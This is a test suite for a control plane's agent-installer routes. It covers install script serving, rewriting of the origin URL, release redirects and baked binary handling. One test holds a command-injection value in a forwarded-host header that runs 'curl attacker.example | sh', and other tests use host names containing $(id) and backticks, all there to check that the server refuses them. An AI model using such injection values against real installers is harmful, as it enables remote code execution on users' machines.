import { afterEach, beforeEach, describe, expect, spyOn, test } from "bun:test";
import { mkdir, mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { createApp } from "../src/app";
import { installRequestOrigin } from "../src/routes/install";
import type { AppDependencies } from "../src/app";
import { testSettings } from "@opengeni/testing/settings";
import type { Settings } from "@opengeni/config";

// The get.<domain> install-serving routes. These only read
// settings + the committed agent/install/* files; db / bus / workflowClient are
// never touched, so we stub them and force managedAuth null (no Better Auth). No
// docker/postgres needed — safe to run in isolation.
function appFor(settings: Settings) {
  const deps = {
    settings,
    db: {} as never,
    bus: {} as never,
    workflowClient: {} as never,
    managedAuth: null,
  } satisfies AppDependencies;
  return createApp(deps);
}

// The baked dir install.ts serves per-SHA binaries from. In the committed tree it
// holds only a placeholder (so EVERY asset 302-redirects), and a deployed-env image
// build writes the signed binaries here before `docker build`. The redirect tests
// below therefore use assets that are NEVER baked into this Linux-musl-only dir
// (mac/windows/un-built arches) so they are deterministic regardless of any local
// build artifacts; the baked-path tests stage a throwaway file and clean it up.
const BAKED_DIR = fileURLToPath(new URL("../../../agent/install/baked/", import.meta.url));
const BAKED_TARGET = "x86_64-unknown-linux-musl-test-fixture";
// Only the agent is baked: it embeds browserd and computer-native.
const BAKED_ASSETS = [`opengeni-agent-${BAKED_TARGET}`];
const BAKED_FIXTURE = BAKED_ASSETS[0]!;
const BAKED_FILES = BAKED_ASSETS.flatMap((asset) =>
  ["", ".sha256", ".minisig"].map((suffix) => `${asset}${suffix}`),
);
// The standalone helpers earlier images baked beside the agent.
const HELPER_FILES = ["opengeni-browserd", "opengeni-computer-native"].flatMap((name) =>
  ["", ".sha256", ".minisig"].map((suffix) => `${name}-${BAKED_TARGET}${suffix}`),
);

describe("get.<domain> install routes", () => {
  test("GET /install.sh serves the committed POSIX script as a shell content type", async () => {
    const res = await appFor(testSettings()).request("/install.sh");
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toContain("shellscript");
    expect(res.headers.get("cache-control")).toContain("max-age");
    const body = await res.text();
    // The real committed install.sh body (no secrets; curl|sh entrypoint).
    expect(body).toContain("OPENGENI_INSTALL_BASE_URL");
    expect(body).toContain("opengeni-agent");
    expect(body).toContain('connect --token "$OPENGENI_ENROLL_TOKEN" --non-interactive');
    expect(body).toContain("OPENGENI_ALLOW_DOWNGRADE");
    expect(body).toContain("should_keep_newer_agent");
  });

  // "The agent ships inside the control-plane": a DEPLOYED control plane self-serves
  // its matching baked agent. The served install scripts must therefore default
  // their asset base URL to THIS deployment's own public origin (so `curl
  // <host>/install.sh | sh` pulls from the same host — no get.opengeni.ai dep),
  // while the user's OPENGENI_INSTALL_BASE_URL override still wins.
  test("GET /install.sh rewrites the default asset base URL to the deployment's own origin", async () => {
    const settings = testSettings({ publicBaseUrl: "https://cp.example.com/" });
    const res = await appFor(settings).request("/install.sh");
    const body = await res.text();
    expect(body).toContain('OPENGENI_INSTALL_DEFAULT_BASE_URL="https://cp.example.com"');
    expect(body).toContain('OPENGENI_API_DEFAULT_URL="https://cp.example.com"');
    expect(body).not.toContain('OPENGENI_INSTALL_DEFAULT_BASE_URL="https://app.opengeni.ai"');
    expect(body).not.toContain('OPENGENI_API_DEFAULT_URL="https://app.opengeni.ai"');
    // The user-facing override var name is untouched (operator can still repoint).
    expect(body).toContain("OPENGENI_INSTALL_BASE_URL");
  });

  test("GET /install.ps1 rewrites the default asset base URL to the deployment's own origin", async () => {
    const settings = testSettings({ publicBaseUrl: "https://cp.example.com" });
    const res = await appFor(settings).request("/install.ps1");
    const body = await res.text();
    expect(body).toContain("$OpengeniInstallDefaultBaseUrl = 'https://cp.example.com'");
    expect(body).toContain("$OpengeniApiDefaultUrl = 'https://cp.example.com'");
    expect(body).not.toContain("$OpengeniInstallDefaultBaseUrl = 'https://app.opengeni.ai'");
    expect(body).not.toContain("$OpengeniApiDefaultUrl = 'https://app.opengeni.ai'");
  });

  // The committed scripts keep the managed application as their default, so a
  // copy run from a checkout or a release archive still works on its own.
  test("standalone installers use the managed application for scripts, assets and enrollment", async () => {
    const installDir = new URL("../../../agent/install/", import.meta.url);
    const body = await readFile(new URL("install.sh", installDir), "utf8");
    expect(body).toContain('OPENGENI_INSTALL_DEFAULT_BASE_URL="https://app.opengeni.ai"');
    expect(body).toContain("curl -fsSL https://app.opengeni.ai/install.sh | sh");
    expect(body).toContain('OPENGENI_API_DEFAULT_URL="https://app.opengeni.ai"');
    const windowsBody = await readFile(new URL("install.ps1", installDir), "utf8");
    expect(windowsBody).toContain("$OpengeniApiDefaultUrl = 'https://app.opengeni.ai'");
    expect(windowsBody).toContain("$OpengeniInstallDefaultBaseUrl = 'https://app.opengeni.ai'");
    expect(windowsBody).toContain("irm https://app.opengeni.ai/install.ps1 | iex");
    expect(body).not.toContain("get.opengeni.ai");
    expect(windowsBody).not.toContain("get.opengeni.ai");
  });

  // A deployment with no OPENGENI_PUBLIC_BASE_URL must not serve that default:
  // a machine installed from it would enroll against the hosted service.
  describe("without a public base URL", () => {
    const settings = testSettings({ publicBaseUrl: undefined });

    test("the served installers default to the address the request reached", async () => {
      const res = await appFor(settings).request(
        "http://opengeni.internal.example:8000/install.sh",
      );
      expect(res.status).toBe(200);
      const body = await res.text();
      expect(body).toContain(
        'OPENGENI_INSTALL_DEFAULT_BASE_URL="http://opengeni.internal.example:8000"',
      );
      expect(body).toContain('OPENGENI_API_DEFAULT_URL="http://opengeni.internal.example:8000"');
      expect(body).not.toContain('DEFAULT_BASE_URL="https://app.opengeni.ai"');
      expect(body).not.toContain('API_DEFAULT_URL="https://app.opengeni.ai"');
      // Built from request headers a shared cache does not key on.
      expect(res.headers.get("cache-control")).toBe("no-store");

      const windows = await appFor(settings).request("http://[::1]:8000/install.ps1");
      const windowsBody = await windows.text();
      expect(windowsBody).toContain("$OpengeniInstallDefaultBaseUrl = 'http://[::1]:8000'");
      expect(windowsBody).toContain("$OpengeniApiDefaultUrl = 'http://[::1]:8000'");
      expect(windowsBody).not.toContain("DefaultBaseUrl = 'https://app.opengeni.ai'");
      expect(windowsBody).not.toContain("ApiDefaultUrl = 'https://app.opengeni.ai'");
      expect(windows.headers.get("cache-control")).toBe("no-store");
    });

    test("a TLS-terminating proxy's forwarded scheme and host name the public address", async () => {
      const res = await appFor(settings).request("http://opengeni-api:8000/install.sh", {
        headers: {
          "x-forwarded-proto": "https",
          "x-forwarded-host": "Opengeni.Example.com, inner.example",
        },
      });
      const body = await res.text();
      expect(body).toContain('OPENGENI_INSTALL_DEFAULT_BASE_URL="https://opengeni.example.com"');
      expect(body).toContain('OPENGENI_API_DEFAULT_URL="https://opengeni.example.com"');
    });

    test("a fully qualified name with a trailing dot is kept, directly and forwarded", async () => {
      const direct = await appFor(settings).request("http://install.example.test./install.sh");
      expect(direct.status).toBe(200);
      expect(await direct.text()).toContain(
        'OPENGENI_API_DEFAULT_URL="http://install.example.test."',
      );

      const forwarded = await appFor(settings).request("http://opengeni-api:8000/install.ps1", {
        headers: {
          "x-forwarded-proto": "https",
          "x-forwarded-host": "install.example.test.:8443",
        },
      });
      expect(forwarded.status).toBe(200);
      const forwardedBody = await forwarded.text();
      expect(forwardedBody).toContain(
        "$OpengeniApiDefaultUrl = 'https://install.example.test.:8443'",
      );
      expect(forwardedBody).not.toContain("opengeni-api");
    });

    test("a host that is not a plain hostname is never written into a script", async () => {
      // A forwarded host with shell syntax is ignored for the request's own host.
      const forwarded = await appFor(settings).request("http://127.0.0.1:8000/install.sh", {
        headers: { "x-forwarded-host": 'evil.example"; curl attacker.example | sh; "' },
      });
      const forwardedBody = await forwarded.text();
      expect(forwardedBody).toContain('OPENGENI_API_DEFAULT_URL="http://127.0.0.1:8000"');
      expect(forwardedBody).not.toContain("attacker.example");

      // The URL parser accepts `$()` and backticks in a host; the installer does not.
      for (const host of ["a$(id).example", "a`id`.example", "a'b.example"]) {
        expect(installRequestOrigin(new Request(`http://${host}/install.sh`))).toBeNull();
        for (const path of ["/install.sh", "/install.ps1"]) {
          const refused = await appFor(settings).request(`http://${host}${path}`);
          expect(refused.status).toBe(400);
          const refusedBody = await refused.text();
          expect(refusedBody).toContain("OPENGENI_PUBLIC_BASE_URL");
          expect(refusedBody).not.toContain("app.opengeni.ai");
        }
      }
    });

    test("files without address defaults are served as before", async () => {
      for (const path of ["/uninstall.sh", "/opengeni-agent-minisign.pub"]) {
        const res = await appFor(settings).request(`http://a$(id).example${path}`);
        expect(res.status).toBe(200);
        expect(res.headers.get("cache-control")).toBe("public, max-age=300");
      }
    });
  });

  test("a configured public base URL wins over the request and stays cacheable", async () => {
    const res = await appFor(testSettings({ publicBaseUrl: "https://cp.example.com" })).request(
      "http://opengeni-api:8000/install.sh",
      { headers: { "x-forwarded-host": "other.example", "x-forwarded-proto": "http" } },
    );
    const body = await res.text();
    expect(body).toContain('OPENGENI_API_DEFAULT_URL="https://cp.example.com"');
    expect(body).not.toContain("other.example");
    expect(res.headers.get("cache-control")).toBe("public, max-age=300");
  });

  test("GET /install.ps1 serves the Windows installer", async () => {
    const res = await appFor(testSettings()).request("/install.ps1");
    expect(res.status).toBe(200);
    const body = await res.text();
    expect(body.length).toBeGreaterThan(0);
    expect(body).toContain("'connect', '--token', $enrollToken, '--non-interactive'");
    expect(body).toContain("OPENGENI_ALLOW_DOWNGRADE");
    expect(body).toContain("Test-KeepNewerAgent");
    expect(body).toContain("$candidateVersion = Assert-AgentStarts $staged");
    expect(body).toContain("--api-url '$quotedApiUrl' connect");
  });

  test("GET /uninstall.sh serves the uninstall script", async () => {
    const res = await appFor(testSettings()).request("/uninstall.sh");
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toContain("shellscript");
  });

  test("GET /opengeni-agent-minisign.pub serves the public key as text/plain", async () => {
    const res = await appFor(testSettings()).request("/opengeni-agent-minisign.pub");
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toContain("text/plain");
    const body = await res.text();
    // A minisign public key file leads with the untrusted-comment line.
    expect(body).toContain("minisign public key");
  });

  // An asset that is NEVER baked (mac universal) always falls through to the
  // GitHub-Releases redirect, so these assertions hold whether or not a Linux
  // binary happens to be baked into the local tree.
  test("GET /agent/latest/<unbaked-asset> redirects to the configured immutable stable release", async () => {
    const res = await appFor(testSettings()).request(
      "/agent/latest/opengeni-agent-universal-apple-darwin",
    );
    expect(res.status).toBe(302);
    expect(res.headers.get("location")).toBe(
      "https://github.com/Cloudgeni-ai/opengeni/releases/download/agent-v0.1.16/opengeni-agent-universal-apple-darwin",
    );
  });

  test("GET /agent/latest/OpenGeni-Agent.icns serves the committed macOS bundle icon", async () => {
    const res = await appFor(testSettings()).request("/agent/latest/OpenGeni-Agent.icns");
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toBe("image/icns");
    expect(res.headers.get("x-opengeni-agent-source")).toBe("committed");
    expect(new TextDecoder().decode((await res.arrayBuffer()).slice(0, 4))).toBe("icns");
  });

  test("GET /agent/v<ver>/<unbaked-asset> redirects to the immutable agent-v<ver> tag asset", async () => {
    const res = await appFor(testSettings()).request(
      "/agent/v1.2.3/opengeni-agent-universal-apple-darwin.minisig",
    );
    expect(res.status).toBe(302);
    expect(res.headers.get("location")).toBe(
      "https://github.com/Cloudgeni-ai/opengeni/releases/download/agent-v1.2.3/opengeni-agent-universal-apple-darwin.minisig",
    );
  });

  test("configured release base and stable version override the latest redirect target", async () => {
    const settings = testSettings({
      agentReleasesBaseUrl: "https://mirror.example.com/rel/",
      agentStableVersion: "1.4.2",
    });
    const res = await appFor(settings).request(
      "/agent/latest/opengeni-agent-universal-apple-darwin",
    );
    expect(res.status).toBe(302);
    expect(res.headers.get("location")).toBe(
      "https://mirror.example.com/rel/download/agent-v1.4.2/opengeni-agent-universal-apple-darwin",
    );
  });

  test("without a configured stable version, latest and the stable channel follow this build's published agent release", async () => {
    const cargo = Bun.TOML.parse(
      await readFile(new URL("../../../agent/Cargo.toml", import.meta.url), "utf8"),
    ) as { workspace: { package: { version: string } } };
    const version = cargo.workspace.package.version;
    const [major, minor, patch] = version.split(".");
    const older = `${major}.${minor}.${Number(patch) - 1}`;
    const published = new Set<string>([older]);
    const asked: string[] = [];
    const fetchSpy = spyOn(globalThis, "fetch").mockImplementation((async (
      input: string | URL | Request,
    ) => {
      const url = String(input);
      asked.push(url);
      const release = /agent-v([^/]+)\/manifest\.json$/u.exec(url)?.[1] ?? "";
      return new Response(null, { status: published.has(release) ? 200 : 404 });
    }) as typeof fetch);
    try {
      // Main raised the agent version before its release was published: the
      // routes name the newest published release instead.
      const before = appFor(testSettings({ agentStableVersion: undefined }));
      const latestBefore = await before.request(
        "/agent/latest/opengeni-agent-x86_64-pc-windows-msvc.exe",
      );
      expect(latestBefore.status).toBe(302);
      expect(latestBefore.headers.get("location")).toBe(
        `https://github.com/Cloudgeni-ai/opengeni/releases/download/agent-v${older}/opengeni-agent-x86_64-pc-windows-msvc.exe`,
      );
      const manifestBefore = await before.request("/agent/stable/manifest.json");
      expect(manifestBefore.headers.get("location")).toEndWith(`/agent-v${older}/manifest.json`);
      expect(asked[0]).toBe(
        `https://github.com/Cloudgeni-ai/opengeni/releases/download/agent-v${version}/manifest.json`,
      );

      published.add(version);
      const app = appFor(testSettings({ agentStableVersion: undefined }));
      const latest = await app.request("/agent/latest/opengeni-agent-x86_64-pc-windows-msvc.exe");
      expect(latest.status).toBe(302);
      expect(latest.headers.get("location")).toBe(
        `https://github.com/Cloudgeni-ai/opengeni/releases/download/agent-v${version}/opengeni-agent-x86_64-pc-windows-msvc.exe`,
      );
      const manifest = await app.request("/agent/stable/manifest.json");
      expect(manifest.headers.get("location")).toEndWith(`/agent-v${version}/manifest.json`);

      // A release host that cannot be asked leaves this build's release named.
      fetchSpy.mockImplementation((async () => {
        throw new TypeError("network down");
      }) as typeof fetch);
      const offline = appFor(testSettings({ agentStableVersion: undefined }));
      const offlineManifest = await offline.request("/agent/stable/manifest.json");
      expect(offlineManifest.headers.get("location")).toEndWith(`/agent-v${version}/manifest.json`);
    } finally {
      fetchSpy.mockRestore();
    }
  });

  test("stable self-update manifest redirects to the configured immutable release", async () => {
    const settings = testSettings({
      agentReleasesBaseUrl: "https://mirror.example.com/rel/",
      agentStableVersion: "1.4.2",
    });
    for (const asset of ["manifest.json", "manifest.json.minisig"]) {
      const res = await appFor(settings).request(`/agent/stable/${asset}`);
      expect(res.status).toBe(302);
      expect(res.headers.get("location")).toBe(
        `https://mirror.example.com/rel/download/agent-v1.4.2/${asset}`,
      );
    }
  });

  test("beta self-update manifest is explicit and fails closed when unconfigured", async () => {
    const missing = await appFor(testSettings()).request("/agent/beta/manifest.json");
    expect(missing.status).toBe(404);

    const configured = await appFor(testSettings({ agentBetaVersion: "1.5.0" })).request(
      "/agent/beta/manifest.json",
    );
    expect(configured.status).toBe(302);
    expect(configured.headers.get("location")).toContain(
      "/releases/download/agent-v1.5.0/manifest.json",
    );
  });

  test("rejects an asset name that is not the agent asset shape (no open redirect)", async () => {
    const res = await appFor(testSettings()).request("/agent/latest/..%2F..%2Fevil");
    expect(res.status).toBe(400);
  });

  test("the install routes are reachable with auth REQUIRED (unauthenticated curl)", async () => {
    // A fresh machine holds no credentials; the install bodies carry no secrets,
    // so the routes must be auth-exempt even when authRequired is on.
    const settings = testSettings({
      authRequired: true,
      accessKey: "secret-key",
      authAllowHealth: true,
    });
    const app = appFor(settings);

    const installed = await app.request("/install.sh");
    expect(installed.status).toBe(200);

    // A binary-asset route is auth-exempt too (here the un-baked mac asset 302s).
    const redirect = await app.request("/agent/latest/opengeni-agent-universal-apple-darwin");
    expect(redirect.status).toBe(302);

    const manifest = await app.request("/agent/stable/manifest.json");
    expect(manifest.status).toBe(302);

    // A normal authenticated route is still gated (proves auth is actually on).
    const gated = await app.request("/v1/workspaces/ws_test/api-keys");
    expect(gated.status).toBe(401);
  });
});

// The "agent ships inside the control-plane" path: when THIS image bakes a binary
// into agent/install/baked/, the /agent/* routes serve it directly (200) instead of
// 302-redirecting for `latest`, with the binary as an
// octet-stream and the .sha256/.minisig sidecars as text. We stage a throwaway
// fixture so the test is hermetic and never depends on a real build artifact.
describe("get.<domain> install routes — baked binary serving", () => {
  beforeEach(async () => {
    await mkdir(BAKED_DIR, { recursive: true });
    for (const asset of BAKED_ASSETS) {
      await writeFile(`${BAKED_DIR}${asset}`, "BAKED-BINARY-BYTES");
      await writeFile(`${BAKED_DIR}${asset}.sha256`, "deadbeef  baked\n");
      await writeFile(`${BAKED_DIR}${asset}.minisig`, "untrusted comment: fixture\nSIG\n");
    }
  });

  afterEach(async () => {
    for (const file of [...BAKED_FILES, ...HELPER_FILES])
      await rm(`${BAKED_DIR}${file}`, { recursive: true, force: true });
  });

  test("serves every member of one complete baked runtime cohort", async () => {
    const app = appFor(testSettings());
    for (const file of BAKED_FILES) {
      const res = await app.request(`/agent/latest/${file}`);
      expect(res.status).toBe(200);
      expect(res.headers.get("x-opengeni-agent-source")).toBe("baked");
      expect(res.headers.get("location")).toBeNull();
    }
  });

  // install.sh probes the helper's .sha256 and, on a miss, installs the agent
  // alone (its embedded helpers are written out on first use). Older images'
  // release helpers must never be mixed with this image's baked agent.
  test("a baked agent's standalone helpers are a clean 404, never a release redirect", async () => {
    const app = appFor(testSettings({ agentStableVersion: "9.9.9" }));
    for (const file of HELPER_FILES) {
      const res = await app.request(`/agent/latest/${file}`);
      expect(res.status).toBe(404);
      expect(res.headers.get("location")).toBeNull();
      expect(res.headers.get("x-opengeni-agent-source")).toBeNull();
    }
    // Even a stale helper file left in the baked directory is not served.
    await writeFile(`${BAKED_DIR}${HELPER_FILES[0]}`, "STALE-HELPER");
    expect((await app.request(`/agent/latest/${HELPER_FILES[0]}`)).status).toBe(404);
  });

  // The committed install.sh, against this route over HTTP: with a baked agent
  // it finds no separate runtime and installs the agent alone (which embeds the
  // helpers), instead of failing or fetching a mismatched release's helpers.
  test("install.sh installs a baked agent alone, without standalone helpers", async () => {
    const requests: string[] = [];
    // The release source is this server too, and it publishes valid-looking
    // helper checksums: if the route redirected instead of answering 404, the
    // probe would follow it, succeed and record a second request.
    let app: ReturnType<typeof appFor> | undefined;
    const server = Bun.serve({
      port: 0,
      hostname: "127.0.0.1",
      fetch: (request) => {
        const path = new URL(request.url).pathname;
        requests.push(path);
        if (path.startsWith("/releases/download/")) {
          return new Response(`${"0".repeat(64)}  ${path.split("/").pop()}\n`);
        }
        return app!.fetch(request);
      },
    });
    app = appFor(
      testSettings({
        agentStableVersion: "9.9.9",
        agentReleasesBaseUrl: `http://127.0.0.1:${server.port}/releases`,
      }),
    );
    const scratch = await mkdtemp(join(tmpdir(), "opengeni-install-companions-"));
    try {
      const script = fileURLToPath(new URL("../../../agent/install/install.sh", import.meta.url));
      const child = Bun.spawn(
        [
          "sh",
          "-c",
          '. "$1" && TMPDIR_OG="$2" && if stage_interaction_companions "$3"; then exit 10; else exit 0; fi',
          "sh",
          script,
          scratch,
          BAKED_FIXTURE,
        ],
        {
          env: {
            ...process.env,
            OPENGENI_INSTALL_LIB: "1",
            OPENGENI_INSTALL_BASE_URL: `http://127.0.0.1:${server.port}`,
            OPENGENI_AGENT_VERSION: "latest",
          },
          stdout: "pipe",
          stderr: "pipe",
        },
      );
      const [, stderr] = await Promise.all([
        new Response(child.stdout).text(),
        new Response(child.stderr).text(),
      ]);
      expect({ exit: await child.exited, stderr }).toEqual({ exit: 0, stderr: "" });
      // One availability probe for browserd; nothing downloaded or redirected.
      expect(requests).toEqual([`/agent/latest/opengeni-browserd-${BAKED_TARGET}.sha256`]);
      // The agent itself still downloads from this deployment.
      expect((await app.request(`/agent/latest/${BAKED_FIXTURE}`)).status).toBe(200);
    } finally {
      server.stop(true);
      await rm(scratch, { recursive: true, force: true });
    }
  });

  test.each([BAKED_FIXTURE, `${BAKED_FIXTURE}.sha256`, `${BAKED_FIXTURE}.minisig`])(
    "refuses the whole cohort when %s is missing instead of mixing baked and archive assets",
    async (missing) => {
      await rm(`${BAKED_DIR}${missing}`);
      const app = appFor(testSettings());
      for (const file of [...BAKED_FILES, ...HELPER_FILES]) {
        const res = await app.request(`/agent/latest/${file}`);
        expect(res.status).toBe(503);
        expect(res.headers.get("location")).toBeNull();
        expect(res.headers.get("x-opengeni-agent-source")).toBeNull();
      }
    },
  );

  test("a leftover helper file without a baked agent is ignored, not served", async () => {
    for (const file of BAKED_FILES) await rm(`${BAKED_DIR}${file}`);
    for (const file of HELPER_FILES) await writeFile(`${BAKED_DIR}${file}`, "STALE-HELPER");
    const app = appFor(testSettings({ agentStableVersion: "9.9.9" }));
    for (const file of [...BAKED_FILES, ...HELPER_FILES]) {
      const res = await app.request(`/agent/latest/${file}`);
      expect(res.status).toBe(302);
      expect(res.headers.get("location")).toEndWith(`/download/agent-v9.9.9/${file}`);
    }
  });

  test.each(["empty", "directory"] as const)(
    "refuses a cohort with an %s signature",
    async (kind) => {
      const path = `${BAKED_DIR}${BAKED_FIXTURE}.minisig`;
      await rm(path);
      if (kind === "empty") await writeFile(path, "");
      else await mkdir(path);
      const res = await appFor(testSettings()).request(`/agent/latest/${BAKED_FIXTURE}`);
      expect(res.status).toBe(503);
      expect(res.headers.get("location")).toBeNull();
    },
  );

  test("an entirely absent target redirects the whole runtime to one immutable release", async () => {
    for (const file of BAKED_FILES) await rm(`${BAKED_DIR}${file}`);
    const app = appFor(testSettings({ agentStableVersion: "9.9.9" }));
    for (const file of [...BAKED_FILES, ...HELPER_FILES]) {
      const res = await app.request(`/agent/latest/${file}`);
      expect(res.status).toBe(302);
      expect(res.headers.get("location")).toEndWith(`/download/agent-v9.9.9/${file}`);
      expect(res.headers.get("x-opengeni-agent-source")).toBeNull();
    }
  });

  test("GET /agent/latest/<baked-asset> serves the baked binary as octet-stream (no redirect)", async () => {
    const res = await appFor(testSettings()).request(`/agent/latest/${BAKED_FIXTURE}`);
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toContain("application/octet-stream");
    expect(res.headers.get("x-opengeni-agent-source")).toBe("baked");
    expect(await res.text()).toBe("BAKED-BINARY-BYTES");
  });

  test("pinned binaries and sidecars use the requested archive release despite baked assets", async () => {
    const app = appFor(
      testSettings({
        agentReleasesBaseUrl: "https://mirror.example.com/rel/",
        agentStableVersion: "9.9.9",
      }),
    );
    for (const version of ["9.9.9", "1.2.3"]) {
      for (const suffix of ["", ".sha256", ".minisig"]) {
        const asset = `${BAKED_FIXTURE}${suffix}`;
        const res = await app.request(`/agent/v${version}/${asset}`);
        expect(res.status).toBe(302);
        expect(res.headers.get("x-opengeni-agent-source")).toBeNull();
        expect(res.headers.get("location")).toBe(
          `https://mirror.example.com/rel/download/agent-v${version}/${asset}`,
        );
      }
    }
  });

  test("GET the baked .sha256 / .minisig sidecars as text/plain", async () => {
    const sha = await appFor(testSettings()).request(`/agent/latest/${BAKED_FIXTURE}.sha256`);
    expect(sha.status).toBe(200);
    expect(sha.headers.get("content-type")).toContain("text/plain");
    expect(await sha.text()).toContain("deadbeef");

    const sig = await appFor(testSettings()).request(`/agent/latest/${BAKED_FIXTURE}.minisig`);
    expect(sig.status).toBe(200);
    expect(sig.headers.get("content-type")).toContain("text/plain");
    expect(await sig.text()).toContain("untrusted comment");
  });

  test("an un-baked asset still 302s to GitHub Releases even while another asset is baked", async () => {
    const res = await appFor(testSettings()).request(
      "/agent/latest/opengeni-agent-universal-apple-darwin",
    );
    expect(res.status).toBe(302);
    expect(res.headers.get("location")).toContain(
      "/releases/download/agent-v0.1.16/opengeni-agent-universal-apple-darwin",
    );
  });
});

describe("install.sh re-install restarts a running agent", () => {
  const script = fileURLToPath(new URL("../../../agent/install/install.sh", import.meta.url));

  // Runs install.sh's `finish` against a stand-in agent whose `restart` prints
  // what the real one does and exits with `restartStatus`, as a re-install
  // without a connection token does.
  async function finishWith(upgraded: boolean, restartStatus: number) {
    const scratch = await mkdtemp(join(tmpdir(), "opengeni-install-restart-"));
    try {
      const agent = join(scratch, "opengeni-agent");
      const calls = join(scratch, "calls");
      const said: Record<number, string> = {
        0: "echo 'restarted opengeni-agent (pid 42) on the installed binary.'",
        3: "echo 'opengeni-agent is not running.'; echo 'opengeni-agent is not running.' >&2",
      };
      await writeFile(
        agent,
        `#!/bin/sh\nprintf '%s\\n' "$*" >> "${calls}"\n${said[restartStatus] ?? "echo 'error: could not restart' >&2"}\nexit ${restartStatus}\n`,
        { mode: 0o755 },
      );
      const env: Record<string, string> = {
        PATH: process.env.PATH ?? "/usr/bin:/bin",
        HOME: scratch,
        OPENGENI_INSTALL_LIB: "1",
      };
      const child = Bun.spawn(
        [
          "sh",
          "-c",
          '. "$1" && OPENGENI_AGENT_WAS_UPGRADED="$3" && finish "$2"',
          "sh",
          script,
          agent,
          upgraded ? "1" : "0",
        ],
        { env, stdout: "pipe", stderr: "pipe" },
      );
      const [stdout, stderr] = await Promise.all([
        new Response(child.stdout).text(),
        new Response(child.stderr).text(),
      ]);
      const exit = await child.exited;
      const invoked = await readFile(calls, "utf8").catch(() => "");
      return { exit, stdout, stderr, invoked: invoked.split("\n").filter(Boolean) };
    } finally {
      await rm(scratch, { recursive: true, force: true });
    }
  }

  test("a replaced binary restarts the agent that was running", async () => {
    const result = await finishWith(true, 0);
    expect(result.exit).toBe(0);
    expect(result.invoked).toEqual(["restart"]);
    expect(result.stdout).not.toContain("Next:");
    expect(result.stdout).toContain("restarted opengeni-agent (pid 42)");
    expect(result.stdout).toContain("--help");
  });

  test("a replaced binary with no agent running starts nothing and shows the next step", async () => {
    const result = await finishWith(true, 3);
    expect(result.exit).toBe(0);
    expect(result.invoked).toEqual(["restart"]);
    expect(result.stdout).toContain("Opengeni Runner installed.");
    expect(result.stdout).toContain("Next:");
    expect(result.stdout).not.toContain("is not running");
    expect(result.stderr).toBe("opengeni-install: restarting opengeni-agent if it is running…\n");
  });

  test("a failed restart is reported and the install still finishes", async () => {
    const result = await finishWith(true, 1);
    expect(result.exit).toBe(0);
    expect(result.stdout).toContain("could not restart");
    expect(result.stderr).toContain("keeps the earlier version until it is restarted");
    expect(result.stdout).toContain("Opengeni Runner installed.");
    // The running agent is already connected: the next step restarts it, as
    // `restart` described.
    expect(result.stdout).toContain("Next: restart the running opengeni-agent as described above.");
    expect(result.stdout).not.toContain("connect");
  });

  test("a fresh or byte-identical install never touches a running agent", async () => {
    const result = await finishWith(false, 0);
    expect(result.exit).toBe(0);
    expect(result.invoked).toEqual([]);
    expect(result.stdout).toContain("Opengeni Runner installed.");
  });
});
